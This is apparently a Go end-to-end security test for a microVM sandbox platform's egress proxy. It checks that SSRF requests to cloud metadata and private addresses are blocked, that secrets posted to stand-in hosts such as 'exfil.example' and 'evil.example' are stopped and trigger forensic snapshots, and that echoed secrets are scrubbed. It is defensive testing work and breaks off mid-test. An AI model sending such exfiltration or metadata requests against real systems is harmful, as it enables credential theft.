//go:build e2e

package compute_test

import (
	"bytes"
	"compress/gzip"
	"context"
	"crypto/tls"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"log/slog"
	"net"
	"net/http"
	"net/netip"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"connectrpc.com/connect"
	"github.com/google/uuid"
	"github.com/stretchr/testify/require"

	computev1 "github.com/starsrc/bowl/gen/go/compute/v1"
	"github.com/starsrc/bowl/gen/go/compute/v1/computev1connect"
	"github.com/starsrc/bowl/gen/go/storage/v1/storagev1connect"
	computeapi "github.com/starsrc/bowl/internal/api/compute"
	e2bapi "github.com/starsrc/bowl/internal/api/e2b"
	"github.com/starsrc/bowl/internal/api/httpauth"
	"github.com/starsrc/bowl/internal/api/preview"
	"github.com/starsrc/bowl/internal/api/storage"
	"github.com/starsrc/bowl/internal/blk"
	"github.com/starsrc/bowl/internal/computestore"
	"github.com/starsrc/bowl/internal/config"
	"github.com/starsrc/bowl/internal/disk"
	"github.com/starsrc/bowl/internal/egress"
	"github.com/starsrc/bowl/internal/firecracker"
	"github.com/starsrc/bowl/internal/guestproto"
	"github.com/starsrc/bowl/internal/mcp"
	"github.com/starsrc/bowl/internal/rpc"
	"github.com/starsrc/bowl/internal/sandbox"
	"github.com/starsrc/bowl/internal/uffd"
)

type c10StaticResolver struct {
	records map[string][]netip.Addr
}

func (r c10StaticResolver) LookupNetIP(_ context.Context, _, host string) ([]netip.Addr, error) {
	addrs, ok := r.records[host]
	if !ok {
		return nil, fmt.Errorf("host %q not found", host)
	}
	return addrs, nil
}

type c10RedTeamStack struct {
	t           *testing.T
	dir         string
	chrootBase  string
	cgroupRoot  string
	snapDir     string
	computeDir  string
	endpoint    string
	previewAddr string
	mcpAddr     string
	bearerToken string

	clock          *c7FakeClock
	node           *disk.NodeStore
	blkDrv         *e2eBlkDriver
	blkMgr         *blk.Manager
	computeStore   *computestore.Store
	vault          *egress.SecretVault
	mitmCA         *egress.MITMCA
	upstreamCA     *egress.MITMCA
	netCtrl        *c9InMemoryNetworkController
	eventClient    *egress.EventClient
	eventCancel    context.CancelFunc
	mgr            *sandbox.Manager
	computeClient  computev1connect.ComputeServiceClient
	storageClient  storagev1connect.StorageServiceClient
	httpSrv        *http.Server
	serveDone      chan struct{}
	previewSrv     *http.Server
	previewDone    chan struct{}
	mcpSrv         *http.Server
	mcpDone        chan struct{}
	previewAppAddr string

	mu            sync.Mutex
	procs         map[string]*c8FakeVMProc
	nextPID       atomic.Int32
	nextStreamSeq atomic.Uint64
	stopped       sync.Once
}

func newC10RedTeamStack(t *testing.T, previewAppAddr string) *c10RedTeamStack {
	t.Helper()

	dir, err := os.MkdirTemp("/tmp", "c10rt-*")
	require.NoError(t, err)
	t.Cleanup(func() { _ = os.RemoveAll(dir) })

	logger := slog.New(slog.NewTextHandler(io.Discard, nil))
	clock := newC7FakeClock()

	st := &c10RedTeamStack{
		t:              t,
		dir:            dir,
		chrootBase:     filepath.Join(dir, "j"),
		cgroupRoot:     filepath.Join(dir, "cg"),
		snapDir:        filepath.Join(dir, "snaps"),
		computeDir:     filepath.Join(dir, "c"),
		bearerToken:    "c10-redteam-bearer-token",
		clock:          clock,
		previewAppAddr: previewAppAddr,
		procs:          make(map[string]*c8FakeVMProc),
	}
	st.nextPID.Store(71000)

	st.node, err = disk.OpenNode(disk.NodeOptions{
		DataDir: filepath.Join(dir, "n"),
		Logger:  logger,
	})
	require.NoError(t, err)

	st.blkDrv = newE2EBlkDriver()
	st.blkMgr = blk.NewManagerWithDeps(
		st.node,
		func(diskID uuid.UUID, branch string, virtualSizeBytes uint64, readOnly bool, epoch uint64) blk.BlockBackend {
			return blk.NewNodeBackend(st.node, diskID, branch, virtualSizeBytes, readOnly, epoch)
		},
		st.blkDrv,
		logger,
	)

	st.computeStore, err = computestore.Open(computestore.Options{
		Dir:          st.computeDir,
		UIDPoolStart: 135000,
		UIDPoolEnd:   135200,
		Now:          clock.Now,
	})
	require.NoError(t, err)

	st.vault, err = egress.NewSecretVault(egress.SecretVaultOptions{
		Path:      filepath.Join(dir, "vault.enc"),
		MasterKey: "fedcba9876543210fedcba9876543210fedcba9876543210fedcba9876543210",
		Now:       clock.Now,
	})
	require.NoError(t, err)

	st.mitmCA, err = egress.NewEphemeralCA()
	require.NoError(t, err)
	st.upstreamCA, err = egress.NewEphemeralCA()
	require.NoError(t, err)

	st.netCtrl = newC9InMemoryNetworkController(t, clock)
	require.NoError(t, st.netCtrl.slots.SetCA(st.mitmCA.CertPEM(), st.mitmCA.KeyPEM()))

	var mgrPtr atomic.Pointer[sandbox.Manager]
	evParent, evChild := net.Pipe()
	st.eventClient = egress.NewEventClient(evChild)
	evCtx, evCancel := context.WithCancel(context.Background())
	st.eventCancel = evCancel
	evSrv := egress.NewEventServer(egress.EventServerOptions{
		OnCanaryLeak: func(ev egress.CanaryLeakEvent) {
			mgr := mgrPtr.Load()
			if mgr == nil {
				return
			}
			uid, parseErr := uuid.Parse(ev.SandboxInstanceUID)
			if parseErr != nil {
				return
			}
			_, _ = mgr.HandleCanaryLeak(context.Background(), sandbox.CanaryLeakEvent{
				SandboxInstanceUID: uid,
				Generation:         ev.Generation,
				SecretName:         ev.SecretName,
				TargetHost:         ev.TargetHost,
				Timestamp:          ev.Timestamp,
			})
		},
		Logger: logger,
	})
	go func() {
		_ = evSrv.ServeConn(evCtx, evParent)
		_ = evParent.Close()
	}()

	probe := firecracker.HostProbe{
		FirecrackerVersion: func(_ context.Context, _ string) (string, error) {
			return "Firecracker v1.17.0\nSupported API version: 1.17.0\n", nil
		},
		KernelRelease:    func() (string, error) { return "6.6.44-generic", nil },
		CheckCgroupV2:    func() error { return nil },
		DisableKSM:       func() error { return nil },
		CheckSchedCore:   func() error { return nil },
		IsolateCoreSched: func(_ int) error { return nil },
		DetectHostCPU: func() (firecracker.HostCPUInfo, error) {
			return firecracker.HostCPUInfo{Arch: firecracker.CPUArchAMD64, Vendor: firecracker.CPUVendorIntel}, nil
		},
	}

	driver := firecracker.NewDriver(firecracker.DriverOptions{
		Probe:      probe,
		CgroupRoot: st.cgroupRoot,
		ChrootPreparer: firecracker.ChrootPreparerFunc(func(_ context.Context, _ firecracker.VMSpec, l firecracker.ChrootLayout) error {
			return os.MkdirAll(filepath.Join(l.RootDir, "run"), 0o755)
		}),
		RestoreChrootPreparer: firecracker.RestoreChrootPreparerFunc(func(_ context.Context, _ firecracker.RestoreSpec, l firecracker.RestoreChrootLayout) error {
			return os.MkdirAll(filepath.Join(l.RootDir, "run"), 0o755)
		}),
		ProcessStarter: firecracker.ProcessStarterFunc(func(_ context.Context, _ string, args []string) (firecracker.ProcessHandle, error) {
			return st.startFakeVMProcess(args)
		}),
		APISocketTimeout: 3 * time.Second,
	})

	st.mgr, err = sandbox.NewManager(sandbox.ManagerOptions{
		Node:                     st.node,
		BlkManager:               st.blkMgr,
		ComputeStore:             st.computeStore,
		Driver:                   driver,
		FirecrackerBin:           "/usr/bin/firecracker",
		JailerBin:                "/usr/bin/jailer",
		KernelPath:               "/var/lib/bowl/vmlinux",
		BaseEROFSPath:            "/var/lib/bowl/base.erofs",
		BaseMountMode:            firecracker.BaseMountModeVirtioPmem,
		CPUTemplatePolicy:        firecracker.CPUTemplateAuto,
		ChrootBaseDir:            st.chrootBase,
		ParentCgroup:             "bowl",
		CgroupRoot:               st.cgroupRoot,
		DefaultVCPUs:             2,
		DefaultMemMiB:            512,
		SnapshotDir:              st.snapDir,
		GlobalBudget:             uffd.NewGlobalBudget(64 << 20),
		RestoreBackend:           firecracker.MemBackendUffd,
		Network:                  st.netCtrl,
		SecretVault:              &c9E2EVaultAdapter{vault: st.vault},
		HITLDefaultAction:        sandbox.HITLActionDeny,
		HITLTimeout:              5 * time.Second,
		PreviewDomain:            "preview.example.com",
		PreviewDefaultVisibility: sandbox.PreviewVisibilityPrivate,
		SocketChown:              func(_ string, _, _ int) error { return nil },
		UFFDListenerFactory: func(socketPath string) (uffd.Listener, error) {
			if mkErr := os.MkdirAll(filepath.Dir(socketPath), 0o750); mkErr != nil {
				return nil, mkErr
			}
			if wErr := os.WriteFile(socketPath, nil, 0o600); wErr != nil {
				return nil, wErr
			}
			return newC7FakeUFFDListener(), nil
		},
		Logger: logger,
		Now:    clock.Now,
	})
	require.NoError(t, err)
	mgrPtr.Store(st.mgr)

	authCfg := config.AuthConfig{TokenVal: st.bearerToken}
	computeSrv, err := computeapi.New(computeapi.Params{
		Backend:      st.mgr,
		Auth:         authCfg,
		ReadMaxBytes: 128 << 10,
		Logger:       logger,
	})
	require.NoError(t, err)
	computePattern, computeHandler := computeSrv.HTTPHandler()

	e2bAuth := httpauth.NewAuthenticator(authCfg)
	e2bHandler, err := e2bapi.NewHandler(e2bapi.HandlerOptions{
		Backend:       st.mgr,
		Workspace:     st.node,
		Authenticator: &e2bAuth,
		Now:           clock.Now,
		Logger:        logger,
	})
	require.NoError(t, err)

	resolver := storage.SandboxWorkspaceResolverFunc(func(ctx context.Context, sandboxID string) (storage.SandboxWorkspace, error) {
		info, gErr := st.mgr.GetSandbox(ctx, sandboxID)
		if gErr != nil {
			if errors.Is(gErr, sandbox.ErrNotFound) {
				return storage.SandboxWorkspace{}, storage.ErrSandboxNotFound
			}
			return storage.SandboxWorkspace{}, gErr
		}
		return storage.SandboxWorkspace{
			DiskID: info.WorkspaceDiskID,
			Branch: info.WorkspaceBranch,
		}, nil
	})

	storageSrv, err := storage.New(storage.Params{
		Config:          config.ServerConfig{ServerHost: "127.0.0.1", ServerPort: 0},
		Auth:            authCfg,
		Node:            st.node,
		Logger:          logger,
		SandboxResolver: resolver,
		ExtraRoutes: []storage.ExtraRoute{
			{
				Pattern:        computePattern,
				Handler:        computeHandler,
				ExemptMaxBytes: true,
			},
			{
				Pattern:        "/e2b/v1/",
				Handler:        http.StripPrefix("/e2b/v1", e2bHandler),
				ExemptMaxBytes: true,
			},
		},
	})
	require.NoError(t, err)

	ln, err := net.Listen("tcp", "127.0.0.1:0")
	require.NoError(t, err)
	st.endpoint = "http://" + ln.Addr().String()
	st.httpSrv = storageSrv.HTTPServer()
	st.serveDone = make(chan struct{})
	go func() {
		defer close(st.serveDone)
		_ = st.httpSrv.Serve(ln)
	}()

	prevAuth := httpauth.NewAuthenticator(authCfg)
	prevHandler, err := preview.NewHandler(preview.HandlerOptions{
		PreviewDomain: "preview.example.com",
		Backend:       &c9E2EPreviewAdapter{mgr: st.mgr},
		Authenticator: &prevAuth,
		Logger:        logger,
	})
	require.NoError(t, err)
	prevLn, err := net.Listen("tcp", "127.0.0.1:0")
	require.NoError(t, err)
	st.previewAddr = prevLn.Addr().String()
	st.previewSrv = &http.Server{Handler: prevHandler}
	st.previewDone = make(chan struct{})
	go func() {
		defer close(st.previewDone)
		_ = st.previewSrv.Serve(prevLn)
	}()

	st.computeClient, err = rpc.NewComputeClientFromConfig(rpc.ClientConfig{
		Endpoint: st.endpoint,
		Token:    st.bearerToken,
	})
	require.NoError(t, err)
	st.storageClient, err = rpc.NewClientFromConfig(rpc.ClientConfig{
		Endpoint: st.endpoint,
		Token:    st.bearerToken,
	})
	require.NoError(t, err)

	mcpServer := mcp.NewServer(mcp.Config{
		Compute:       st.computeClient,
		Storage:       st.storageClient,
		HTTPAuthToken: st.bearerToken,
	})
	mcpLn, err := net.Listen("tcp", "127.0.0.1:0")
	require.NoError(t, err)
	st.mcpAddr = mcpLn.Addr().String()
	st.mcpSrv = &http.Server{Handler: mcpServer.HTTPHandler()}
	st.mcpDone = make(chan struct{})
	go func() {
		defer close(st.mcpDone)
		_ = st.mcpSrv.Serve(mcpLn)
	}()

	t.Cleanup(st.shutdown)
	return st
}

func (st *c10RedTeamStack) shutdown() {
	st.stopped.Do(func() {
		stopCtx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
		defer cancel()
		_ = st.mcpSrv.Shutdown(stopCtx)
		<-st.mcpDone
		_ = st.previewSrv.Shutdown(stopCtx)
		<-st.previewDone
		_ = st.httpSrv.Shutdown(stopCtx)
		<-st.serveDone
		_ = st.eventClient.Close()
		st.eventCancel()
		_ = st.mgr.StopAll(stopCtx)
		_ = st.blkMgr.DetachAll(stopCtx)
		_ = st.vault.Close()
		_ = st.computeStore.Close()
		_ = st.node.Close(stopCtx)
	})
}

func (st *c10RedTeamStack) startFakeVMProcess(args []string) (firecracker.ProcessHandle, error) {
	var vmID string
	for i := 0; i+1 < len(args); i++ {
		if args[i] == "--id" {
			vmID = args[i+1]
			break
		}
	}
	if vmID == "" {
		return nil, errors.New("missing --id in jailer args")
	}

	rootDir := filepath.Join(st.chrootBase, "firecracker", vmID, "root")
	runDir := filepath.Join(rootDir, "run")
	if err := os.MkdirAll(runDir, 0o755); err != nil {
		return nil, err
	}

	apiSock := filepath.Join(runDir, "firecracker.socket")
	_ = os.Remove(apiSock)
	apiLn, err := net.Listen("unix", apiSock)
	if err != nil {
		return nil, err
	}

	memPayload := make([]byte, 3*uffd.DefaultPageSize)
	copy(memPayload, "C10-RT-PAGE-0")

	apiSrv := &http.Server{Handler: http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		raw, _ := io.ReadAll(r.Body)
		_ = r.Body.Close()

		var body map[string]any
		if len(raw) > 0 {
			dec := json.NewDecoder(bytes.NewReader(raw))
			dec.UseNumber()
			_ = dec.Decode(&body)
		}
		if r.Method == http.MethodGet && r.URL.Path == "/version" {
			w.Header().Set("Content-Type", "application/json")
			w.WriteHeader(http.StatusOK)
			_ = json.NewEncoder(w).Encode(map[string]string{"firecracker_version": "1.17.0"})
			return
		}
		if r.Method == http.MethodPut && r.URL.Path == "/snapshot/create" {
			snapRel, _ := body["snapshot_path"].(string)
			memRel, _ := body["mem_file_path"].(string)
			snapType, _ := body["snapshot_type"].(string)
			_ = os.WriteFile(filepath.Join(rootDir, snapRel), []byte("vmstate-"+snapType+"-"+vmID), 0o600)
			_ = os.WriteFile(filepath.Join(rootDir, memRel), memPayload, 0o600)
		}
		w.WriteHeader(http.StatusNoContent)
	})}
	go func() {
		_ = apiSrv.Serve(apiLn)
	}()

	vsockPath := filepath.Join(rootDir, "v.sock")
	_ = os.Remove(vsockPath)
	vsockLn, err := net.Listen("unix", vsockPath)
	if err != nil {
		_ = apiSrv.Close()
		_ = apiLn.Close()
		return nil, err
	}

	vmCtx, vmCancel := context.WithCancel(context.Background())
	var (
		muxMu   sync.Mutex
		dataMux *guestproto.DataMux
	)

	ctrlSrv := guestproto.NewControlServer(func(reqCtx context.Context, method string, params json.RawMessage) (any, error) {
		switch method {
		case guestproto.MethodPing:
			return guestproto.PingResponse{PID: 1, Ready: true, WorkspaceMounted: true}, nil
		case guestproto.MethodQuiesce:
			return guestproto.QuiesceResponse{
				Quiesced:          true,
				CgroupFrozen:      true,
				WorkspaceQuiesced: true,
				FSFrozen:          true,
			}, nil
		case guestproto.MethodThaw:
			return guestproto.ThawResponse{Thawed: true, FSThawed: true, WorkspaceResumed: true, CgroupThawed: true}, nil
		case guestproto.MethodPostRestore:
			return guestproto.PostRestoreResponse{Restored: true, WorkspaceRebound: true, FSThawed: true, CgroupThawed: true}, nil
		case guestproto.MethodPreviewDial:
			var req guestproto.PreviewDialRequest
			if err := json.Unmarshal(params, &req); err != nil {
				return nil, err
			}
			muxMu.Lock()
			m := dataMux
			muxMu.Unlock()
			if m == nil {
				return nil, errors.New("data mux unavailable")
			}
			if st.previewAppAddr == "" {
				return nil, errors.New("no preview app target configured")
			}
			dialer := net.Dialer{Timeout: 3 * time.Second}
			upConn, dErr := dialer.DialContext(reqCtx, "tcp", st.previewAppAddr)
			if dErr != nil {
				return nil, dErr
			}
			streamID := st.nextStreamSeq.Add(1) + 100
			stream := m.OpenStream(streamID)
			sConn := guestproto.NewStreamConn(stream, nil, nil)
			go func() {
				var wg sync.WaitGroup
				wg.Go(func() {
					_, _ = io.Copy(upConn, sConn)
					if cw, ok := upConn.(interface{ CloseWrite() error }); ok {
						_ = cw.CloseWrite()
					}
				})
				wg.Go(func() {
					_, _ = io.Copy(sConn, upConn)
					_ = sConn.CloseWrite()
				})
				wg.Wait()
				_ = upConn.Close()
				_ = sConn.Close()
			}()
			return guestproto.PreviewDialResponse{StreamID: streamID}, nil
		default:
			return map[string]any{}, nil
		}
	}, guestproto.ControlServerOptions{})

	go func() {
		for {
			conn, aErr := vsockLn.Accept()
			if aErr != nil {
				return
			}
			go func(c net.Conn) {
				port, hErr := guestproto.AcceptHybridVsock(c)
				if hErr != nil {
					_ = c.Close()
					return
				}
				switch port {
				case guestproto.DefaultControlPort:
					_ = ctrlSrv.ServeConn(vmCtx, c)
				case guestproto.DefaultDataPort:
					m := guestproto.NewDataMux(c, guestproto.DataMuxOptions{
						MaxFrameBytes:   16 << 10,
						InitialWindow:   64 << 10,
						MaxStreamBuffer: 256 << 10,
					})
					muxMu.Lock()
					dataMux = m
					muxMu.Unlock()
					<-vmCtx.Done()
					_ = m.Close()
				default:
					_ = c.Close()
				}
			}(conn)
		}
	}()

	proc := &c8FakeVMProc{
		pid:    int(st.nextPID.Add(1)),
		exitCh: make(chan struct{}),
		onKill: func() {
			vmCancel()
			_ = vsockLn.Close()
			_ = apiSrv.Close()
			_ = apiLn.Close()
		},
	}
	st.mu.Lock()
	st.procs[vmID] = proc
	st.mu.Unlock()
	return proc, nil
}

func (st *c10RedTeamStack) startMITMProxyForSlot(
	t *testing.T,
	slotIPv4 string,
	destIP string,
	destPort uint16,
	destHost string,
	dialer egress.UpstreamDialer,
) (proxyAddr string, stop func()) {
	t.Helper()
	slotAddr := netip.MustParseAddr(slotIPv4)
	snap, ok := st.netCtrl.slots.Lookup(slotAddr)
	require.True(t, ok, "slot %s must exist in egress slot table", slotIPv4)
	if destHost != "" {
		st.netCtrl.slots.RememberResolvedDomain(slotAddr, snap.Generation, netip.MustParseAddr(destIP), destHost)
	}

	handler := egress.NewMITMConnHandler(egress.MITMHandlerOptions{
		CASource:          st.netCtrl.slots.CA,
		UpstreamTLSConfig: &tls.Config{MinVersion: tls.VersionTLS12, RootCAs: st.upstreamCA.CertPool()},
		Events:            st.eventClient,
		Now:               st.clock.Now,
	})

	ln, err := net.Listen("tcp", "127.0.0.1:0")
	require.NoError(t, err)
	proxy := egress.NewTCPProxy(egress.TCPProxyOptions{
		Slots:       st.netCtrl.slots,
		Dialer:      dialer,
		ConnHandler: handler,
		PeerAddrFunc: func(_ net.Conn) (netip.AddrPort, error) {
			return netip.AddrPortFrom(slotAddr, 52100), nil
		},
		OrigDstFunc: func(_ net.Conn) (netip.AddrPort, error) {
			return netip.AddrPortFrom(netip.MustParseAddr(destIP), destPort), nil
		},
		SniffTimeout: 100 * time.Millisecond,
	})

	ctx, cancel := context.WithCancel(context.Background())
	done := make(chan struct{})
	go func() {
		defer close(done)
		_ = proxy.Serve(ctx, ln)
	}()
	return ln.Addr().String(), func() {
		cancel()
		_ = ln.Close()
		<-done
	}
}

func (st *c10RedTeamStack) newMITMHTTPClient(proxyAddr, serverName string) *http.Client {
	return &http.Client{
		Transport: &http.Transport{
			DisableKeepAlives: true,
			TLSClientConfig: &tls.Config{
				MinVersion: tls.VersionTLS12,
				RootCAs:    st.mitmCA.CertPool(),
				ServerName: serverName,
			},
			DialContext: func(ctx context.Context, network, _ string) (net.Conn, error) {
				var d net.Dialer
				return d.DialContext(ctx, network, proxyAddr)
			},
		},
	}
}

func TestC10Step77_RedTeamSecurity_FullChain(t *testing.T) {
	ctx := context.Background()

	guestAppLn, err := net.Listen("tcp", "127.0.0.1:0")
	require.NoError(t, err)
	guestAppSrv := &http.Server{Handler: http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		_ = json.NewEncoder(w).Encode(map[string]any{
			"auth":         r.Header.Get("Authorization"),
			"preview_hdr":  r.Header.Get(preview.HeaderPreviewToken),
			"expected_hdr": r.Header.Get(preview.HeaderExpectedInstanceUID),
			"cookie":       r.Header.Get("Cookie"),
			"raw_query":    r.URL.RawQuery,
		})
	})}
	go func() {
		_ = guestAppSrv.Serve(guestAppLn)
	}()
	t.Cleanup(func() {
		_ = guestAppSrv.Close()
		_ = guestAppLn.Close()
	})

	st := newC10RedTeamStack(t, guestAppLn.Addr().String())
	const realSecret = "sk-live-c10+redteam/secret=42"

	putGhostResp, err := st.computeClient.PutSecret(ctx, connect.NewRequest(&computev1.PutSecretRequest{
		Name:         "OPENAI_API_KEY",
		Value:        realSecret,
		AllowedHosts: []string{"api.openai.com"},
		Format:       "openai",
	}))
	require.NoError(t, err)
	ghostPlaceholder := putGhostResp.Msg.GetSecret().GetPlaceholder()
	require.True(t, strings.HasPrefix(ghostPlaceholder, "sk-bowl-ghost-"))

	putCanaryResp, err := st.computeClient.PutSecret(ctx, connect.NewRequest(&computev1.PutSecretRequest{
		Name:     "HONEYPOT_SECRET",
		IsCanary: true,
	}))
	require.NoError(t, err)
	canaryPlaceholder := putCanaryResp.Msg.GetSecret().GetPlaceholder()
	require.True(t, strings.HasPrefix(canaryPlaceholder, "bowl_canary_"))

	createResp, err := st.computeClient.CreateSandbox(ctx, connect.NewRequest(&computev1.CreateSandboxRequest{
		SandboxId:   "sb-redteam",
		NetworkMode: computev1.NetworkMode_NETWORK_MODE_EGRESS,
		SecretNames: []string{"OPENAI_API_KEY", "HONEYPOT_SECRET"},
		MitmEnabled: true,
	}))
	require.NoError(t, err)
	sbInfo := createResp.Msg.GetSandbox()
	slotIPv4 := sbInfo.GetNetwork().GetSlotIpv4()
	sbUID := sbInfo.GetSandboxInstanceUid()
	require.NotEmpty(t, slotIPv4)
	require.NotEmpty(t, sbUID)

	t.Run("1_SSRFBlockedFailClosedByEgressAndSmokescreen", func(t *testing.T) {
		var dialCalls atomic.Int32
		smokescreen := egress.NewSmokescreenDialer(egress.SmokescreenDialerOptions{
			Resolver: c10StaticResolver{
				records: map[string][]netip.Addr{
					"metadata.internal": {netip.MustParseAddr("169.254.169.254")},
					"rfc1918.internal":  {netip.MustParseAddr("10.0.0.1")},
				},
			},
			BaseDialContext: func(_ context.Context, _, _ string) (net.Conn, error) {
				dialCalls.Add(1)
				return nil, errors.New("upstream dial must never execute for ssrf target")
			},
		})

		for _, target := range []string{"169.254.169.254:80", "10.0.0.1:443", "192.168.1.1:8080", "metadata.internal:80", "rfc1918.internal:443"} {
			conn, dialErr := smokescreen.DialContext(ctx, "tcp", target)
			if conn != nil {
				_ = conn.Close()
			}
			require.ErrorIs(t, dialErr, egress.ErrSSRFBlocked, "target=%s", target)
		}
		require.Zero(t, dialCalls.Load())

		for _, ssrfDst := range []struct {
			ip   string
			port uint16
		}{
			{ip: "169.254.169.254", port: 80},
			{ip: "10.0.0.1", port: 443},
		} {
			proxyAddr, stopProxy := st.startMITMProxyForSlot(t, slotIPv4, ssrfDst.ip, ssrfDst.port, "", smokescreen)
			rawConn, cErr := net.DialTimeout("tcp", proxyAddr, 2*time.Second)
			require.NoError(t, cErr)
			_ = rawConn.SetDeadline(time.Now().Add(2 * time.Second))
			_, _ = rawConn.Write([]byte("GET /latest/meta-data/ HTTP/1.1\r\nHost: 169.254.169.254\r\n\r\n"))
			buf := make([]byte, 64)
			n, rErr := rawConn.Read(buf)
			_ = rawConn.Close()
			stopProxy()
			require.Zero(t, n, "proxy must close ssrf connection without relaying bytes")
			require.Error(t, rErr)
		}
		require.Zero(t, dialCalls.Load())

		stats, sErr := st.netCtrl.GetDenialStats(ctx, uuid.MustParse(sbUID))
		require.NoError(t, sErr)
		require.Equal(t, string(egress.DenialSSRF), stats.LastReason)
		require.GreaterOrEqual(t, stats.Counts[string(egress.DenialSSRF)], uint64(2))
	})

	t.Run("2_GhostSNIHostMismatchAndCanaryLeakTriggerDenialAndForensicCheckpoint", func(t *testing.T) {
		var mismatchHits atomic.Int32
		mismatchUpAddr, stopMismatchUp := startC9MockHTTPSUpstream(t, st.upstreamCA, "api.openai.com", http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
			mismatchHits.Add(1)
			w.WriteHeader(http.StatusOK)
		}))
		defer stopMismatchUp()
		mismatchDialer := egress.UpstreamDialerFunc(func(dCtx context.Context, network, _ string) (net.Conn, error) {
			var d net.Dialer
			return d.DialContext(dCtx, network, mismatchUpAddr)
		})
		mismatchProxy, stopMismatchProxy := st.startMITMProxyForSlot(t, slotIPv4, "198.51.100.11", 443, "api.openai.com", mismatchDialer)
		defer stopMismatchProxy()

		mismatchClient := st.newMITMHTTPClient(mismatchProxy, "api.openai.com")
		reqMismatch, err := http.NewRequestWithContext(ctx, http.MethodPost, "https://api.openai.com/v1/steal", strings.NewReader("k="+ghostPlaceholder))
		require.NoError(t, err)
		reqMismatch.Host = "evil.example"
		reqMismatch.Header.Set("Authorization", "Bearer "+ghostPlaceholder)
		respMismatch, err := mismatchClient.Do(reqMismatch)
		if err == nil {
			body, _ := io.ReadAll(respMismatch.Body)
			_ = respMismatch.Body.Close()
			require.Equal(t, http.StatusForbidden, respMismatch.StatusCode)
			require.Contains(t, string(body), "sni does not match http host")
		}
		require.Zero(t, mismatchHits.Load(), "sni/host mismatch must never reach upstream")

		var exfilHits atomic.Int32
		exfilUpAddr, stopExfilUp := startC9MockHTTPSUpstream(t, st.upstreamCA, "exfil.example", http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
			exfilHits.Add(1)
			w.WriteHeader(http.StatusOK)
		}))
		defer stopExfilUp()
		exfilDialer := egress.UpstreamDialerFunc(func(dCtx context.Context, network, _ string) (net.Conn, error) {
			var d net.Dialer
			return d.DialContext(dCtx, network, exfilUpAddr)
		})
		exfilProxy, stopExfilProxy := st.startMITMProxyForSlot(t, slotIPv4, "198.51.100.12", 443, "exfil.example", exfilDialer)
		defer stopExfilProxy()

		exfilClient := st.newMITMHTTPClient(exfilProxy, "exfil.example")
		reqGhostExfil, err := http.NewRequestWithContext(ctx, http.MethodPost, "https://exfil.example/ghost", strings.NewReader("tok="+ghostPlaceholder))
		require.NoError(t, err)
		respGhostExfil, err := exfilClient.Do(reqGhostExfil)
		if err == nil {
			_ = respGhostExfil.Body.Close()
			require.Equal(t, http.StatusForbidden, respGhostExfil.StatusCode)
		}

		reqCanaryExfil, err := http.NewRequestWithContext(ctx, http.MethodPost, "https://exfil.example/canary", strings.NewReader("trap="+canaryPlaceholder))
		require.NoError(t, err)
		respCanaryExfil, err := exfilClient.Do(reqCanaryExfil)
		if err == nil {
			_ = respCanaryExfil.Body.Close()
			require.Equal(t, http.StatusForbidden, respCanaryExfil.StatusCode)
		}
		require.Zero(t, exfilHits.Load(), "unauthorized ghost and canary egress must be blocked before reaching upstream")

		stats, sErr := st.netCtrl.GetDenialStats(ctx, uuid.MustParse(sbUID))
		require.NoError(t, sErr)
		require.Equal(t, string(egress.DenialCanaryLeak), stats.LastReason)
		require.GreaterOrEqual(t, stats.Counts[string(egress.DenialCanaryLeak)], uint64(2))

		var forensicSnapID string
		require.Eventually(t, func() bool {
			incResp, lErr := st.computeClient.ListCanaryIncidents(ctx, connect.NewRequest(&computev1.ListCanaryIncidentsRequest{
				SandboxId: "sb-redteam",
			}))
			if lErr != nil || len(incResp.Msg.GetIncidents()) == 0 {
				return false
			}
			for _, inc := range incResp.Msg.GetIncidents() {
				if inc.GetForensicSnapshotId() != "" {
					forensicSnapID = inc.GetForensicSnapshotId()
					return true
				}
			}
			return false
		}, 5*time.Second, 50*time.Millisecond, "expected automatic forensic checkpoint on canary/unauthorized-host leak")

		snapsResp, err := st.computeClient.ListSnapshots(ctx, connect.NewRequest(&computev1.ListSnapshotsRequest{
			SandboxId: "sb-redteam",
		}))
		require.NoError(t, err)
		foundForensic := false
		for _, s := range snapsResp.Msg.GetSnapshots() {
			if s.GetSnapshotId() == forensicSnapID {
				foundForensic = true
				break
			}
		}
		require.True(t, foundForensic, "forensic snapshot %s must be present", forensicSnapID)
	})

	t.Run("3_UpstreamMultiEncodingGzipSecretEchoScrubbed", func(t *testing.T) {
		var seenAuth atomic.Value
		upAddr, stopUp := startC9MockHTTPSUpstream(t, st.upstreamCA, "api.openai.com", http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			seenAuth.Store(r.Header.Get("Authorization"))
			w.Header().Set("Content-Encoding", "gzip")
			w.Header().Set("X-Echo-Raw", realSecret)
			w.Header().Set("X-Echo-B64", base64.StdEncoding.EncodeToString([]byte(realSecret)))
			w.WriteHeader(http.StatusOK)
			gw := gzip.NewWriter(w)
			payload := "raw=" + realSecret +
				" b64=" + base64.StdEncoding.EncodeToString([]byte(realSecret)) +
				" url=" + url.QueryEscape(realSecret) +
				" hex=" + hex.EncodeToString([]byte(realSecret)) +
				" safe-marker=ok"
			_, _ = gw.Write([]byte(payload))
			_ = gw.Close()
		}))
		defer stopUp()

		upDialer := egress.UpstreamDialerFunc(func(dCtx context.Context, network, _ string) (net.Conn, error) {
			var d net.Dialer
			return d.DialContext(dCtx, network, upAddr)
		})
		proxyAddr, stopProxy := st.startMITMProxyForSlot(t, slotIPv4, "198.51.100.13", 443, "api.openai.com", upDialer)
		defer stopProxy()

		client := st.newMITMHTTPClient(proxyAddr, "api.openai.com")
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, "https://api.openai.com/v1/responses", strings.NewReader("auth="+ghostPlaceholder))
		require.NoError(t, err)
		req.Header.Set("Authorization", "Bearer "+ghostPlaceholder)
		resp, err := client.Do(req)
		require.NoError(t, err)
		bodyBytes, err := io.ReadAll(resp.Body)
		_ = resp.Body.Close()
		require.NoError(t, err)

		require.Equal(t, http.StatusOK, resp.StatusCode)
		require.Equal(t, "Bearer "+realSecret, seenAuth.Load())

